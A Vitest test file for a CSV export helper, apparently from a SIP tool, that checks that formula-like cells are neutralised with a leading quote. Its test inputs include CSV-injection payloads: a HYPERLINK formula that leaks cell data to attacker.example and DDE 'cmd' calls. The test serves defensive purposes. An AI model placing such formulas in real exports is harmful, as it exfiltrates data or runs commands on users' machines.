import { describe, expect, it } from 'vitest'
import { csvCell, csvText, toCsv } from './csv'

describe('csvText', () => {
  it('stops a spreadsheet from running a cell as a formula', () => {
    for (const formula of [
      '=HYPERLINK("http://attacker.example/?"&A1,"click")',
      '=cmd|\' /C calc\'!A0',
      '+SUM(1,1)',
      '-2+3+cmd|\' /C calc\'!A0',
      '@SUM(1,1)',
      '\t=1+1',
      '\r=1+1',
    ]) {
      const text = csvText(formula)
      expect(text).toBe(`'${formula}`)
      expect(text.startsWith("'")).toBe(true)
    }
  })

  it('leaves phone numbers and plain numbers as they are', () => {
    for (const value of ['+4915112345678', '-12.5', '-1', '+1', '42', '0.5']) {
      expect(csvText(value)).toBe(value)
    }
  })

  it('leaves ordinary SIP values as they are', () => {
    for (const value of [
      'INVITE',
      'sip:alice@example.com',
      '"Alice" <sip:alice@example.com>;tag=1',
      'a=b',
      '10.0.0.1',
      'x-=1',
      '',
    ]) {
      expect(csvText(value)).toBe(value)
    }
  })

  it('turns other values into text', () => {
    expect(csvText(null)).toBe('')
    expect(csvText(undefined)).toBe('')
    expect(csvText(5060)).toBe('5060')
    expect(csvText(-5)).toBe('-5')
    expect(csvText(true)).toBe('true')
    expect(csvText({ a: 1 })).toBe('{"a":1}')
  })
})

describe('csvCell', () => {
  it('quotes the cell and doubles the quotes inside it', () => {
    expect(csvCell('say "hi"')).toBe('"say ""hi"""')
    expect(csvCell('a,b\nc')).toBe('"a,b\nc"')
    expect(csvCell('=1+1')).toBe('"\'=1+1"')
  })
})

describe('toCsv', () => {
  it('writes the header and the rows', () => {
    expect(
      toCsv(
        ['method', 'from_user'],
        [
          ['INVITE', '+4915112345678'],
          ['REGISTER', '=HYPERLINK("http://x/","y")'],
        ],
      ),
    ).toBe('"method","from_user"\n"INVITE","+4915112345678"\n"REGISTER","\'=HYPERLINK(""http://x/"",""y"")"')
  })

  it('treats a column name like any other cell', () => {
    expect(toCsv(['=cmd'], [])).toBe('"\'=cmd"')
  })
})
